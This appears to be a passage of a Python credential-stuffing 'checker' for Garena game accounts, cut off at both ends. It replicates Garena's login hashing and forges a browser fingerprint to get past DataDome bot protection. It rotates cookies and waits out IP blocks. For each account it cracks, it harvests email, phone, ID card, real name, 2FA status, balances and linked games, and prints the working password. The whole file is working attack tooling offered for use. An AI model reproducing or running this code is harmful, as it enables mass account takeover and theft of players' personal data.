⢰⢱⢕⢵⡹⣪⣳⡳⡯⡯⣯⣻⣺⡵⣯⢯⡯⡿⡽⠝⢌⠌⢌⠢⡑⡐⡐⡐⡐⡐⢄⢑⢰⢯⣗⣯⣯⢷⣻⣞⡷⡯⣯⢯⡿⣽⢯⡯⣟⣗⣟⣾⣳⢬⠪⡪⡨⡨⡊⡢⡡⡑⢌⠪⡨⡈⡂⡂⡂⡪⡈⡂⡂⡂⠢⢡⢡⠱⡱⡱⡱⠠⠡⡑⡐⠌⡷⡽⣞⣯⣟⣞⣗⡯⡷⡯⡿⣽⣽⢽
⣝⢮⡺⣜⢮⣳⡳⡽⡽⣽⣺⢞⣵⢿⡽⡯⡿⡝⠅⢅⠅⠅⢅⢑⢐⢐⢐⢐⠐⢌⢂⢢⢿⡽⣞⡷⣯⣟⣗⣯⢿⢽⢯⢿⢽⢯⢿⡽⣯⢷⣻⢾⡽⣯⣗⢆⠢⠢⠢⠢⡂⡊⡢⡑⢔⢐⢐⠐⢔⢌⢌⢂⠢⠨⡈⠢⡱⡱⡱⡑⠅⢅⢑⢐⢌⢂⢪⢯⣻⣞⣾⣳⣻⣺⢽⣫⣟⡷⣯⣟
⢮⡳⣝⢮⣳⡳⡽⡽⣝⡷⡽⣯⢯⣯⢯⡿⠩⠨⠨⠢⠡⡑⡐⡐⡐⡐⡐⢄⣱⡰⣵⣻⡽⣯⢯⣯⢷⣳⣻⣺⢯⢿⣽⣻⣻⡽⣯⢿⡽⣍⡚⢯⣟⡷⡯⣗⣧⢡⠡⡑⢌⢂⢂⢊⠢⡑⢄⢑⢐⢐⢐⠅⠅⢕⢜⢔⢧⢣⠓⠌⢌⢂⢂⠢⠢⠢⡂⢟⣞⣾⣺⣞⣗⡯⣟⣞⡾⣽⣳⣯colorama.Style.RESET_ALL
"""
    print(banner)

class IPManager:
    def __init__(self):
        self.current_ip = None
        self.get_current_ip()
    
    def get_current_ip(self):
        """Get current public IP address"""
        try:
            response = requests.get('https://api.ipify.org', timeout=10)
            if response.status_code == 200:
                self.current_ip = response.text
                return self.current_ip
        except:
            try:
                response = requests.get('https://httpbin.org/ip', timeout=10)
                if response.status_code == 200:
                    self.current_ip = response.json().get('origin', 'Unknown')
                    return self.current_ip
            except:
                self.current_ip = 'Unknown'
        return self.current_ip
    
    def wait_for_ip_change(self):
        """Wait for IP address to change"""
        original_ip = self.current_ip
        logger.error(f"{Colors.RED}🚫 IP BLOCK DETECTED!{Colors.RESET}")
        logger.info(f"{Colors.YELLOW}Current IP: {original_ip}{Colors.RESET}")
        logger.info(f"{Colors.YELLOW}Waiting for IP to change...{Colors.RESET}")
        
        # Wait for IP change with periodic checking
        attempts = 0
        while attempts < 60:  # 5 minutes maximum wait
            time.sleep(5)  # Check every 5 seconds
            new_ip = self.get_current_ip()
            
            if new_ip != original_ip and new_ip != 'Unknown':
                logger.info(f"{Colors.GREEN}✅ New IP detected: {new_ip}{Colors.RESET}")
                logger.info(f"{Colors.GREEN}🔄 Resuming checking process...{Colors.RESET}")
                return True
            
            attempts += 1
            if attempts % 6 == 0:  # Every 30 seconds
                logger.info(f"{Colors.YELLOW}Still waiting for IP change... ({attempts//6}/10 minutes){Colors.RESET}")
        
        logger.error(f"{Colors.RED}❌ IP change not detected after 5 minutes.{Colors.RESET}")
        logger.info(f"{Colors.YELLOW}Please change your IP manually and restart the script.{Colors.RESET}")
        return False

class StatsTracker:
    def __init__(self):
        self.valid = 0
        self.invalid = 0
        self.clean = 0
        self.not_clean = 0
        self.codm = 0
        self.no_codm = 0
        self.lock = Lock()
    
    def update_valid(self, is_clean=False, has_codm=False):
        with self.lock:
            self.valid += 1
            if is_clean:
                self.clean += 1
            else:
                self.not_clean += 1
            if has_codm:
                self.codm += 1
            else:
                self.no_codm += 1
    
    def update_invalid(self):
        with self.lock:
            self.invalid += 1
    
    def get_stats(self):
        with self.lock:
            return {
                'valid': self.valid,
                'invalid': self.invalid,
                'clean': self.clean,
                'not_clean': self.not_clean,
                'codm': self.codm,
                'no_codm': self.no_codm
            }
    
    def display_stats(self):
        stats = self.get_stats()
        return f"[LIVE STATS] VALID [{stats['valid']}] | INVALID [{stats['invalid']}] | CLEAN [{stats['clean']}] | NOT CLEAN [{stats['not_clean']}] | CODM [{stats['codm']}] | NO CODM [{stats['no_codm']}] -> config @kaiszuu"

class CookieManager:
    def __init__(self):
        self.banned_cookies = set()
        self.load_banned_cookies()
        
    def load_banned_cookies(self):
        if os.path.exists('banned_cookies.txt'):
            with open('banned_cookies.txt', 'r') as f:
                self.banned_cookies = set(line.strip() for line in f if line.strip() and '=' in line)
    
    def is_banned(self, cookie):
        return cookie in self.banned_cookies
    
    def mark_banned(self, cookie):
        if cookie and '=' in cookie:  # Only ban valid cookies
            self.banned_cookies.add(cookie)
            with open('banned_cookies.txt', 'a') as f:
                f.write(cookie + '\n')
    
    def get_valid_cookie(self):
        if os.path.exists('fresh_cookies.txt'):
            with open('fresh_cookies.txt', 'r') as f:
                valid_cookies = [c.strip() for c in f.read().splitlines() 
                               if c.strip() and '=' in c and not self.is_banned(c.strip())]
            if valid_cookies:
                return random.choice(valid_cookies)
        return None
    
    def save_cookie(self, cookie):
        if cookie and '=' in cookie and not self.is_banned(cookie):
            with open('fresh_cookies.txt', 'a') as f:
                f.write(cookie + '\n')
            return True
        return False

def encode(plaintext, key):
    key = bytes.fromhex(key)
    plaintext = bytes.fromhex(plaintext)
    cipher = AES.new(key, AES.MODE_ECB)
    ciphertext = cipher.encrypt(plaintext)
    return ciphertext.hex()[:32]

def get_passmd5(password):
    decoded_password = urllib.parse.unquote(password)
    return hashlib.md5(decoded_password.encode('utf-8')).hexdigest()

def hash_password(password, v1, v2):
    passmd5 = get_passmd5(password)
    inner_hash = hashlib.sha256((passmd5 + v1).encode()).hexdigest()
    outer_hash = hashlib.sha256((inner_hash + v2).encode()).hexdigest()
    return encode(passmd5, outer_hash)

def applyck(session, cookie_str):
    session.cookies.clear()
    cookie_dict = {}
    for item in cookie_str.split(";"):
        item = item.strip()  # Clean up whitespace
        if not item:  # Skip empty items
            continue
        try:
            key, value = item.split("=", 1)  # Split only on first '='
            key = key.strip()
            value = value.strip()
            if key and value:  # Only add if both key and value exist
                cookie_dict[key] = value
        except (ValueError, IndexError):
            logger.warning(f"⚠️ Skipping invalid cookie component: {item}")
    session.cookies.update(cookie_dict)
    logger.info(f"✅ Applied Cookie")

def get_datadome_cookie(session):
    url = 'https://dd.garena.com/js/'
    headers = {
        'accept': '*/*',
        'accept-encoding': 'gzip, deflate, br, zstd',
        'accept-language': 'en-US,en;q=0.9',
        'cache-control': 'no-cache',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://account.garena.com',
        'pragma': 'no-cache',
        'referer': 'https://account.garena.com/',
        'sec-ch-ua': '"Google Chrome";v="129", "Not=A?Brand";v="8", "Chromium";v="129"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36'
    }
    payload = {
        'jsData': json.dumps({
            "ttst": 76.70000004768372, "ifov": False, "hc": 4, "br_oh": 824, "br_ow": 1536,
            "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
            "wbd": False, "dp0": True, "tagpu": 5.738121195951787, "wdif": False, "wdifrm": False,
            "npmtm": False, "br_h": 738, "br_w": 260, "isf": False, "nddc": 1, "rs_h": 864,
            "rs_w": 1536, "rs_cd": 24, "phe": False, "nm": False, "jsf": False, "lg": "en-US",
            "pr ": 1.25, "ars_h": 824, "ars_w": 1536, "tz": -480, "str_ss": True, "str_ls": True,
            "str_idb": True, "str_odb": False, "plgod": False, "plg": 5, "plgne": True, "plgre": True,
            "plgof": False, "plggt": False, "pltod": False, "hcovdr": False, "hcovdr2": False,
            "plovdr": False, "plovdr2": False, "ftsovdr": False, "ftsovdr2": False, "lb": False,
            "eva": 33, "lo": False, "ts_mtp": 0, "ts_tec": False, "ts_tsa": False, "vnd": "Google Inc.",
            "bid": "NA", "mmt": "application/pdf,text/pdf", "plu": "PDF Viewer,Chrome PDF Viewer,Chromium PDF Viewer,Microsoft Edge PDF Viewer,WebKit built-in PDF",
            "hdn": False, "awe": False, "geb": False, "dat": False, "med": "defined", "aco": "probably",
            "acots": False, "acmp": "probably", "acmpts": True, "acw": "probably", "acwts": False,
            "acma": "maybe", "acmats": False, "ac3": "", "ac3ts": False, "acf": "probably", "acfts": False,
            "acmp4": "maybe", "acmp4ts": False, "acmp3": "probably", "acmp3ts": False, "acwm": "maybe",
            "acwmts": False, "ocpt": False, "vco": "", "vcots": False, "vch": "probably", "vchts": True,
            "vcw": "probably", "vcwts": True, "vc3": "maybe", "vc3ts": False, "vcmp": "", "vcmpts": False,
            "vcq": "maybe", "vcqts": False, "vc1": "probably", "vc1ts": True, "dvm": 8, "sqt": False,
            "so": "landscape-primary", "bda": False, "wdw": True, "prm": True, "tzp": True, "cvs": True,
            "usb": True, "cap": True, "tbf": False, "lgs": True, "tpd": True
        }),
        'eventCounters': '[]',
        'jsType': 'ch',
        'cid': 'KOWn3t9QNk3dJJJEkpZJpspfb2HPZIVs0KSR7RYTscx5iO7o84cw95j40zFFG7mpfbKxmfhAOs~bM8Lr8cHia2JZ3Cq2LAn5k6XAKkONfSSad99Wu36EhKYyODGCZwae',
        'ddk': 'AE3F04AD3F0D3A462481A337485081',
        'Referer': 'https://account.garena.com/',
        'request': '/',
        'responsePage': 'origin',
        'ddv': '4.35.4'
    }
    data = '&'.join(f'{k}={urllib.parse.quote(str(v))}' for k, v in payload.items())
    retries = 3
    for attempt in range(retries):
        try:
            response = session.post(url, headers=headers, data=data)
            response.raise_for_status()
            response_json = response.json()
            if response_json['status'] == 200 and 'cookie' in response_json:
                cookie_string = response_json['cookie']
                datadome = cookie_string.split(';')[0].split('=')[1]
                return datadome
            else:
                return None
        except requests.exceptions.RequestException:
            if attempt < retries - 1:
                time.sleep(2)
    return None

def prelogin(session, account, max_retries=5):
    url = 'https://sso.garena.com/api/prelogin'
    params = {
        'app_id': '10100',
        'account': account,
        'format': 'json',
        'id': str(int(time.time() * 1000))
    }
    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-encoding': 'gzip, deflate, br, zstd',
        'accept-language': 'en-US,en;q=0.9',
        'cache-control': 'no-cache',
        'connection': 'keep-alive',
        'host': 'sso.garena.com',
        'pragma': 'no-cache',
        'referer': 'https://account.garena.com/',
        'sec-ch-ua': '"Chromium";v="130", "Microsoft Edge";v="130", "Not?A_Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0'
    }
    
    for attempt in range(max_retries):
        try:
            response = session.get(url, headers=headers, params=params)
            
            if response.status_code == 403:
                if attempt == 0:
                    logger.warning(f"❌ 403 Forbidden for {account} ({attempt + 1}/{max_retries})")
                else:
                    print(f"\r{Colors.YELLOW}🔄 Retrying prelogin for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                
                if attempt < max_retries - 1:
                    wait_time = (attempt + 1) * 3
                    time.sleep(wait_time)
                    continue
                else:
                    logger.error(f"❌ Max retries reached for {account}. Giving up.")
                    return None, None, None
            
            response.raise_for_status()
            data = response.json()
            new_datadome = response.cookies.get('datadome')
            
            if 'error' in data:
                if attempt == 0:
                    logger.error(f"❌ Prelogin Account Failed: {account}")
                print(f"\r{Colors.YELLOW}🔄 Retrying prelogin for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                if attempt < max_retries - 1:
                    time.sleep(3)
                    continue
                return None, None, new_datadome
                
            return data.get('v1'), data.get('v2'), new_datadome
            
        except requests.exceptions.HTTPError as e:
            if e.response.status_code == 403:
                if attempt == 0:
                    logger.warning(f"❌ 403 Forbidden for {account} ({attempt + 1}/{max_retries})")
                else:
                    print(f"\r{Colors.YELLOW}🔄 Retrying prelogin for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                
                if attempt < max_retries - 1:
                    wait_time = (attempt + 1) * 3
                    time.sleep(wait_time)
                    continue
                else:
                    logger.error(f"❌ Max retries reached for {account}. Giving up.")
                    return None, None, None
            else:
                if attempt == 0:
                    logger.error(f"❌ HTTP error in prelogin for {account}")
                print(f"\r{Colors.YELLOW}🔄 Retrying prelogin for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                if attempt < max_retries - 1:
                    time.sleep(3)
                    continue
                    
        except Exception as e:
            if attempt == 0:
                logger.error(f"❌ Error fetching prelogin data for {account}")
            print(f"\r{Colors.YELLOW}🔄 Retrying prelogin for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
            if attempt < max_retries - 1:
                time.sleep(3)
                continue
                
    return None, None, None

def login(session, account, password, v1, v2, max_retries=3):
    hashed_password = hash_password(password, v1, v2)
    url = 'https://sso.garena.com/api/login'
    params = {
        'app_id': '10100',
        'account': account,
        'password': hashed_password,
        'redirect_uri': 'https://account.garena.com/',
        'format': 'json',
        'id': str(int(time.time() * 1000))
    }
    headers = {
        'accept': 'application/json, text/plain, */*',
        'referer': 'https://account.garena.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/129.0.0.0 Safari/537.36'
    }
    
    for attempt in range(max_retries):
        try:
            response = session.get(url, headers=headers, params=params)
            
            if response.status_code == 403:
                if attempt == 0:
                    logger.warning(f"❌ 403 Forbidden during login for {account} ({attempt + 1}/{max_retries})")
                else:
                    print(f"\r{Colors.YELLOW}🔄 Retrying login for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                
                if attempt < max_retries - 1:
                    wait_time = (attempt + 1) * 3
                    time.sleep(wait_time)
                    continue
            
            response.raise_for_status()
            data = response.json()
            sso_key = response.cookies.get('sso_key')
            
            if 'error' in data:
                if attempt == 0:
                    logger.error(f"❌ Account Check Failed: {account}")
                print(f"\r{Colors.YELLOW}🔄 Retrying login for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                if attempt < max_retries - 1:
                    time.sleep(2)
                    continue
                return None
                
            return sso_key
            
        except requests.exceptions.HTTPError as e:
            if e.response.status_code == 403:
                if attempt == 0:
                    logger.warning(f"❌ 403 Forbidden during login for {account} ({attempt + 1}/{max_retries})")
                else:
                    print(f"\r{Colors.YELLOW}🔄 Retrying login for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                
                if attempt < max_retries - 1:
                    wait_time = (attempt + 1) * 3
                    time.sleep(wait_time)
                    continue
            else:
                if attempt == 0:
                    logger.error(f"❌ HTTP error in login for {account}")
                print(f"\r{Colors.YELLOW}🔄 Retrying login for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                if attempt < max_retries - 1:
                    time.sleep(2)
                    continue
                    
        except requests.RequestException as e:
            if attempt == 0:
                logger.error(f"❌ Account Check Failed: {account}")
            print(f"\r{Colors.YELLOW}🔄 Retrying login for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
            if attempt < max_retries - 1:
                time.sleep(2)
                continue
                
    return None

def get_codm_info(session, account):
    codm_info = {}
    has_codm = False
    
    try:
        random_id = str(int(time.time() * 1000))
        token_url = "https://auth.garena.com/oauth/token/grant"
        token_headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36",
            "Pragma": "no-cache",
            "Accept": "*/*",
            "Content-Type": "application/x-www-form-urlencoded",
            "Referer": "https://auth.garena.com/universal/oauth?all_platforms=1&response_type=token&locale=en-SG&client_id=100082&redirect_uri=https://auth.codm.garena.com/auth/auth/callback_n?site=https://api-delete-request.codm.garena.co.id/oauth/callback/"
        }
        token_data = "client_id=100082&response_type=token&redirect_uri=https%3A%2F%2Fauth.codm.garena.com%2Fauth%2Fauth%2Fcallback_n%3Fsite%3Dhttps%3A%2F%2Fapi-delete-request.codm.garena.co.id%2Foauth%2Fcallback%2F&format=json&id=" + random_id
        
        token_response = session.post(token_url, headers=token_headers, data=token_data)
        token_data = token_response.json()
        access_token = token_data.get("access_token", "")
        
        if not access_token:
            return has_codm, codm_info
        
        codm_callback_url = f"https://auth.codm.garena.com/auth/auth/callback_n?site=https://api-delete-request.codm.garena.co.id/oauth/callback/&access_token={access_token}"
        callback_headers = {
            "authority": "auth.codm.garena.com",
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "pragma": "no-cache",
            "referer": "https://auth.garena.com/",
            "sec-ch-ua": "\"Chromium\";v=\"107\", \"Not=A?Brand\";v=\"24\"",
            "sec-ch-ua-mobile": "?1",
            "sec-ch-ua-platform": "\"Android\"",
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "same-site",
            "sec-fetch-user": "?1",
            "upgrade-insecure-requests": "1",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36"
        }
        
        callback_response = session.get(codm_callback_url, headers=callback_headers, allow_redirects=False)
        
        api_callback_url = f"https://api-delete-request.codm.garena.co.id/oauth/callback/?access_token={access_token}"
        api_callback_headers = {
            "authority": "api-delete-request.codm.garena.co.id",
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "pragma": "no-cache",
            "referer": "https://auth.garena.com/",
            "sec-ch-ua": "\"Chromium\";v=\"107\", \"Not=A?Brand\";v=\"24\"",
            "sec-ch-ua-mobile": "?1",
            "sec-ch-ua-platform": "\"Android\"",
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "cross-site",
            "sec-fetch-user": "?1",
            "upgrade-insecure-requests": "1",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36"
        }
        
        api_callback_response = session.get(api_callback_url, headers=api_callback_headers, allow_redirects=False)
        location = api_callback_response.headers.get("Location", "")
        
        if "err=3" in location:
            return has_codm, codm_info
        elif "token=" in location:
            token = location.split("token=")[-1].split('&')[0]
            
            check_login_url = "https://api-delete-request.codm.garena.co.id/oauth/check_login/"
            check_headers = {
                "authority": "api-delete-request.codm.garena.co.id",
                "accept": "application/json, text/plain, */*",
                "accept-language": "en-US,en;q=0.9",
                "cache-control": "no-cache",
                "codm-delete-token": token,
                "origin": "https://delete-request.codm.garena.co.id",
                "pragma": "no-cache",
                "referer": "https://delete-request.codm.garena.co.id/",
                "sec-ch-ua": "\"Chromium\";v=\"107\", \"Not=A?Brand\";v=\"24\"",
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-platform": "\"Android\"",
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-site",
                "user-agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36"
            }
            
            check_response = session.get(check_login_url, headers=check_headers)
            check_data = check_response.json()
            
            user_data = check_data.get("user", {})
            if user_data:
                has_codm = True
                codm_level = user_data.get("codm_level", "N/A")
                if codm_level == "N/A" or codm_level == "" or codm_level is None:
                    codm_level = "Unknown"
                
                codm_info = {
                    "codm_nickname": user_data.get("codm_nickname", "N/A"),
                    "codm_level": codm_level,
                    "region": user_data.get("region", "N/A"),
                    "uid": user_data.get("uid", "N/A"),
                    "open_id": user_data.get("open_id", "N/A"),
                    "t_open_id": user_data.get("t_open_id", "N/A")
                }
            
    except Exception:
        pass
    
    return has_codm, codm_info

def get_game_connections(session, account):
    game_info = []
    valid_regions = {'sg', 'ph', 'my', 'tw', 'th', 'id', 'in', 'vn'}
    
    game_mappings = {
        'tw': {
            "100082": "CODM",
            "100067": "FREE FIRE",
            "100070": "SPEED DRIFTERS",
            "100130": "BLACK CLOVER M",
            "100105": "GARENA UNDAWN",
            "100050": "ROV",
            "100151": "DELTA FORCE",
            "100147": "FAST THRILL",
            "100107": "MOONLIGHT BLADE"
        },
        'th': {
            "100067": "FREEFIRE",
            "100055": "ROV",
            "100082": "CODM",
            "100151": "DELTA FORCE",
            "100105": "GARENA UNDAWN",
            "100130": "BLACK CLOVER M",
            "100070": "SPEED DRIFTERS",
            "32836": "FC ONLINE",
            "100071": "FC ONLINE M",
            "100124": "MOONLIGHT BLADE"
        },
        'vn': {
            "32837": "FC ONLINE",
            "100072": "FC ONLINE M",
            "100054": "ROV",
            "100137": "THE WORLD OF WAR"
        },
        'default': {
            "100082": "CODM",
            "100067": "FREEFIRE",
            "100151": "DELTA FORCE",
            "100105": "GARENA UNDAWN",
            "100057": "AOV",
            "100070": "SPEED DRIFTERS",
            "100130": "BLACK CLOVER M",
            "100055": "ROV"
        }
    }

    try:
        token_url = "https://authgop.garena.com/oauth/token/grant"
        token_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
            "Pragma": "no-cache",
            "Accept": "*/*",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        token_data = f"client_id=10017&response_type=token&redirect_uri=https%3A%2F%2Fshop.garena.sg%2F%3Fapp%3D100082&format=json&id={int(time.time() * 1000)}"
        
        token_response = session.post(token_url, headers=token_headers, data=token_data)
        access_token = token_response.json().get("access_token", "")
        
        if not access_token:
            return ["No game connections found"]

        inspect_url = "https://shop.garena.sg/api/auth/inspect_token"
        inspect_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
            "Pragma": "no-cache",
            "Accept": "*/*",
            "Content-Type": "application/json"
        }
        inspect_data = {"token": access_token}
        
        inspect_response = session.post(inspect_url, headers=inspect_headers, json=inspect_data)
        session_key_roles = inspect_response.cookies.get('session_key')
        if not session_key_roles:
            return ["No game connections found"]
        
        inspect_data = inspect_response.json()
        uac = inspect_data.get("uac", "ph").lower()
        region = uac if uac in valid_regions else 'ph'
        
        if region == 'th' or region == 'in':
            base_domain = "termgame.com"
        elif region == 'id':
            base_domain = "kiosgamer.co.id"
        elif region == 'vn':
            base_domain = "napthe.vn"
        else:
            base_domain = f"shop.garena.{region}"
        
        applicable_games = game_mappings.get(region, game_mappings['default'])
        
        for app_id, game_name in applicable_games.items():
            roles_url = f"https://{base_domain}/api/shop/apps/roles"
            params_roles = {'app_id': app_id}
            headers_roles = {
                'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
                'Accept': "application/json, text/plain, */*",
                'Accept-Language': "en-US,en;q=0.5",
                'Accept-Encoding': "gzip, deflate, br, zstd",
                'Connection': "keep-alive",
                'Referer': f"https://{base_domain}/?app={app_id}",
                'Sec-Fetch-Dest': "empty",
                'Sec-Fetch-Mode': "cors",
                'Sec-Fetch-Site': "same-origin",
                'Cookie': f"session_key={session_key_roles}"
            }
            
            try:
                roles_response = session.get(roles_url, params=params_roles, headers=headers_roles)
                roles_data = roles_response.json()
                
                role = None
                if isinstance(roles_data.get("role"), list) and roles_data["role"]:
                    role = roles_data["role"][0]
                elif app_id in roles_data and isinstance(roles_data[app_id], list) and roles_data[app_id]:
                    role = roles_data[app_id][0].get("role", None)
                
                if role:
                    game_info.append(f"[{region.upper()} - {game_name} - {role}]")
            
            except Exception:
                pass
        
        if not game_info:
            game_info.append(f"[{region.upper()} - No Game Detected]")
            
    except Exception:
        game_info.append("[Error fetching game data]")
    
    return game_info

def parse_account_details(data):
    user_info = data.get('user_info', {})
    
    account_info = {
        'uid': user_info.get('uid', 'N/A'),
        'username': user_info.get('username', 'N/A'),
        'nickname': user_info.get('nickname', 'N/A'),
        'email': user_info.get('email', 'N/A'),
        'email_verified': bool(user_info.get('email_v', 0)),
        'email_verified_time': user_info.get('email_verified_time', 0),
        'email_verify_available': bool(user_info.get('email_verify_available', False)),
        
        'security': {
            'password_strength': user_info.get('password_s', 'N/A'),
            'two_step_verify': bool(user_info.get('two_step_verify_enable', 0)),
            'authenticator_app': bool(user_info.get('authenticator_enable', 0)),
            'facebook_connected': bool(user_info.get('is_fbconnect_enabled', False)),
            'facebook_account': user_info.get('fb_account', None),
            'suspicious': bool(user_info.get('suspicious', False))
        },
        
        'personal': {
            'real_name': user_info.get('realname', 'N/A'),
            'id_card': user_info.get('idcard', 'N/A'),
            'id_card_length': user_info.get('idcard_length', 'N/A'),
            'country': user_info.get('acc_country', 'N/A'),
            'country_code': user_info.get('country_code', 'N/A'),
            'mobile_no': user_info.get('mobile_no', 'N/A'),
            'mobile_binding_status': "Bound" if user_info.get('mobile_binding_status', 0) else "Not Bound",
            'extra_data': user_info.get('realinfo_extra_data', {})
        },
        
        'profile': {
            'avatar': user_info.get('avatar', 'N/A'),
            'signature': user_info.get('signature', 'N/A'),
            'shell_balance': user_info.get('shell', 0)
        },
        
        'status': {
            'account_status': "Active" if user_info.get('status', 0) == 1 else "Inactive",
            'whitelistable': bool(user_info.get('whitelistable', False)),
            'realinfo_updatable': bool(user_info.get('realinfo_updatable', False))
        },
        
        'binds': [],
        'game_info': []
    }

    if account_info['email'] != 'N/A':
        account_info['binds'].append('Email')
    if account_info['personal']['mobile_no'] != 'N/A':
        account_info['binds'].append('Phone')
    if account_info['security']['facebook_connected']:
        account_info['binds'].append('Facebook')
    if account_info['personal']['id_card'] != 'N/A':
        account_info['binds'].append('ID Card')

    account_info['bind_status'] = "Clean" if not account_info['binds'] else f"Bound ({', '.join(account_info['binds'])})"
    account_info['is_clean'] = len(account_info['binds']) == 0

    security_indicators = []
    if account_info['security']['two_step_verify']:
        security_indicators.append("2FA")
    if account_info['security']['authenticator_app']:
        security_indicators.append("Auth App")
    if account_info['security']['suspicious']:
        security_indicators.append("⚠️ Suspicious")
    
    account_info['security_status'] = "✅ Normal" if not security_indicators else " | ".join(security_indicators)

    return account_info

def format_success_output(account, password, details, codm_info, game_info, line_color=Colors.CYAN):
    current_date = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    login_history = details.get("login_history", [])
    last_login_info = login_history[0] if login_history else {}
    
    username = details.get('username', account)
    last_login = last_login_info.get('timestamp', 0)
    last_login_date = time.strftime("%Y-%m-%d %H:%M", time.localtime(last_login)) if last_login else "N/A"
    last_login_where = f"{last_login_info.get('source', 'Unknown')} ({last_login_info.get('country', 'Unknown')})" if last_login_info else "Unknown"
 
    ipk = last_login_info.get('ip', 'N/A') if last_login_info else 'N/A'
    ipc = last_login_info.get('country', 'N/A') if last_login_info else 'N/A'
    
    mobile_bound = f"{Colors.GREEN}Yes" if details['personal']['mobile_no'] != 'N/A' else f"{Colors.RED}No"
    email_ver = f"{Colors.GREEN}Verified" if details['email_verified'] else f"{Colors.RED}Not Verified"
    fb_linked = f"{Colors.GREEN}Yes" if details['security']['facebook_connected'] else f"{Colors.RED}No"
    authenticator_enabled = f"{Colors.GREEN}Enabled" if details['security']['authenticator_app'] else f"{Colors.RED}Disabled"
    two_step_enabled = f"{Colors.GREEN}Enabled" if details['security']['two_step_verify'] else f"{Colors.RED}Disabled"
    clean_status = f"{Colors.GREEN}Clean" if details['is_clean'] else f"{Colors.RED}Bound"
    
    safe_avatar = details['profile']['avatar'] if details['profile']['avatar'] != 'N/A' else 'No Avatar'
    
    codm_nickname = codm_info.get('codm_nickname', 'N/A')
    codm_level = codm_info.get('codm_level', 'N/A')
    
    output = f"\n{Colors.LIGHTGREEN_EX}[✔ LOGIN SUCCESSFUL]{colorama.Style.RESET_ALL}\n\n"
    
    output += f"{line_color}╔═══════════════ACCOUNT INFO══════════════════╗{colorama.Style.RESET_ALL}\n"
    output += f"  {Colors.WHITE}↳ Username         : {Colors.BLUE}{username}:{password}\n"
    output += f"  {Colors.WHITE}↳ Last Login       : {Colors.BLUE}{last_login_date}\n"
    output += f"  {Colors.WHITE}↳ Location         : {Colors.BLUE}{last_login_where}\n"
    output += f"  {Colors.WHITE}↳ IP Address       : {Colors.BLUE}{ipk}\n"
    output += f"  {Colors.WHITE}↳ Login Country    : {Colors.BLUE}{ipc}\n"
    output += f"  {Colors.WHITE}↳ User Country     : {Colors.BLUE}{details['personal']['country']}\n"
    output += f"{line_color}╚═════════════════════════════════════════════╝{colorama.Style.RESET_ALL}\n"
    
    output += f"{line_color}╔═══════════════ACCOUNT DETAILS══════════════╗{colorama.Style.RESET_ALL}\n"
    output += f"  {Colors.WHITE}↳ Garena Shells    : {Colors.BLUE}{details['profile']['shell_balance']}\n"
    output += f"  {Colors.WHITE}↳ Avatar URL       : {Colors.WHITE}{safe_avatar}\n"
    output += f"  {Colors.WHITE}↳ Mobile No        : {Colors.WHITE}{details['personal']['mobile_no']}\n"
